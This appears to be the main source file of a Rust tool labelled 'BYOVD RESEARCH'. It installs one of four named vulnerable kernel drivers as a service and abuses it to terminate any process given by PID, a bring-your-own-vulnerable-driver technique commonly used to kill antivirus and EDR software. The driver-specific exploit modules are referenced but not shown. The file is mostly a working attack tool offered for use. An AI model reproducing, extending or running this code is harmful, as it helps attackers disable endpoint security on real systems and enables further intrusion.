mod monprocessex;
mod error;
mod minifilter;
mod usafe;
mod ioctl;

mod utils;

mod filelock;

mod filterport;

mod kvcore;

use crate::filelock::FileLockClient;
use crate::kvcore::KvCoreClient;
use crate::monprocessex::MonProcessEX;
use crate::usafe::UsafeClient;
use std::env;

fn main() {
    let _ = crossterm::execute!(
        std::io::stdout(),
        crossterm::style::SetForegroundColor(crossterm::style::Color::Magenta)
    );

    println!(
        r#"
 ____ __   __ ___ __     __ ____
| __ )\ \ / // _ \\ \   / /|  _ \
|  _ \ \ V /| | | |\ \ / / | | | |
| |_) | | | | |_| | \ V /  | |_| |
|____/  |_|  \___/   \_/   |____/

 ____   _____  ____   _____     _     ____    ____  _   _
|  _ \ | ____|/ ___| | ____|   / \   |  _ \  / ___|| | | |
| |_) ||  _|  \___ \ |  _|    / _ \  | |_) || |    | |_| |
|  _ < | |___  ___) || |___  / ___ \ |  _ < | |___ |  _  |
|_| \_\|_____||____/ |_____|/_/   \_\|_| \_\ \____||_| |_|

 ____   __   __
| __ )  \ \ / /
|  _ \   \ V /
| |_) |   | |
|____/    |_|
 _____ _                           _   ____   ___ ____  _____ _   _
| ____| | ___ _ __ ___   ___ _ __ | |_|___ \ / _ \___ \|___ /| | | |
|  _| | |/ _ \ '_ ` _ \ / _ \ '_ \| __| __) | | | |__) | |_ \| |_| |
| |___| |  __/ | | | | |  __/ | | | |_ / __/| |_| / __/ ___) |  _  |
|_____|_|\___|_| |_| |_|\___|_| |_|\__|_____|\___/_____|____/|_| |_|

    "#
    );

    // param 1 : BYOVD Driver sys
    let args: Vec<String> = env::args().skip(1).collect();
    if args.len() != 2 {
        println!("[!] Usage: BYOVD_RESEARCH.exe <driver-name> <PID>");
        return;
    }

    let raw_driver_name = &args[0];
    let driver_file_name = if raw_driver_name.ends_with(".sys") {
        raw_driver_name.clone()
    } else {
        format!("{}.sys", raw_driver_name)
    };

    let service_name = driver_file_name.trim_end_matches(".sys");

    // Install Minifilter Driver
    let driver_path = match env::current_exe() {
        Ok(mut path) => {
            path.pop();
            path.push(&driver_file_name);
            path
        }
        Err(e) => {
            println!("[!] Failed to get current exe path: {}", e);
            return;
        }
    };

    if !driver_path.exists() {
        println!("[!] Driver file not found at: {:?}", driver_path);
        return;
    }

    // param 2
    let target_pid: u32 = match args[1].parse() {
        Ok(pid) => pid,
        Err(_) => {
            println!("[!] Invalid PID");
            return;
        }
    };
    if target_pid == 0 {
        println!("[!] Invalid PID");
        return;
    }

    if driver_file_name.eq_ignore_ascii_case("usafe.sys") {
        // Create a new UsafeClient instance, which installs and starts the driver, then connects to the communication port.
        let client = match UsafeClient::new(service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize USafe client: {}", e);
                return;
            }
        };

        // Kill the target process by its PID using the UsafeClient.
        match client.kill_process(target_pid) {
            Ok(_) => println!("[+] Successfully killed PID {}", target_pid),
            Err(e) => println!("[!] {}", e),
        }
    } else if driver_file_name.eq_ignore_ascii_case("MonProcessEX.sys") {
        let client = match MonProcessEX::new(&driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize MonProcessEX client: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!("[+] Successfully killed PID {}", target_pid);
            }
            Err(_) => {
                println!("[!] Failed to kill process target pid: {}", target_pid);
            }
        }
    } else if driver_file_name.eq_ignore_ascii_case("FileLock.sys") {
        let client = match FileLockClient::new(&service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize FileLockClient: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!(
                    "[+] Successfully requested termination of PID {}",
                    target_pid
                );
            }
            Err(e) => {
                println!("[!] Failed to kill process {}: {}", target_pid, e);
            }
        }
    } else if driver_file_name.eq_ignore_ascii_case("kvcore.sys") {
        let client = match KvCoreClient::new(&service_name, &driver_path) {
            Ok(c) => c,
            Err(e) => {
                println!("[!] Failed to initialize KvCoreClient: {}", e);
                return;
            }
        };

        match client.kill_process(target_pid) {
            Ok(_) => {
                println!(
                    "[+] Successfully requested termination of PID {}",
                    target_pid
                );
            }
            Err(e) => {
                println!("[!] Failed to kill process {}: {}", target_pid, e);
            }
        }
    } else {
        println!("[!] Unsupported driver: {}", driver_file_name);
        return;
    }
}